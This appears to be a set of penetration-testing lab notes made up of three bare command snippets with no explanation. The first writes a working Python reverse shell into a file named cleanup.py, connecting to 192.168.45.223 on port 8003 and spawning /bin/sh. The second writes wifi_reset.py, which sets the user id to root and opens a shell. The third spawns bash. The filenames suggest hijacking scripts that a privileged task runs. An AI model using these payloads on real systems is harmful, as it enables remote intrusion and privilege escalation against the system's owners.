
```
echo 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.45.223",8003));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty; pty.spawn("/bin/sh")' > cleanup.py
```

```
echo 'import os; os.setuid(0); os.system("/bin/sh")' > wifi_reset.py
```

```
import os;  
  
os.system("/bin/bash")
```
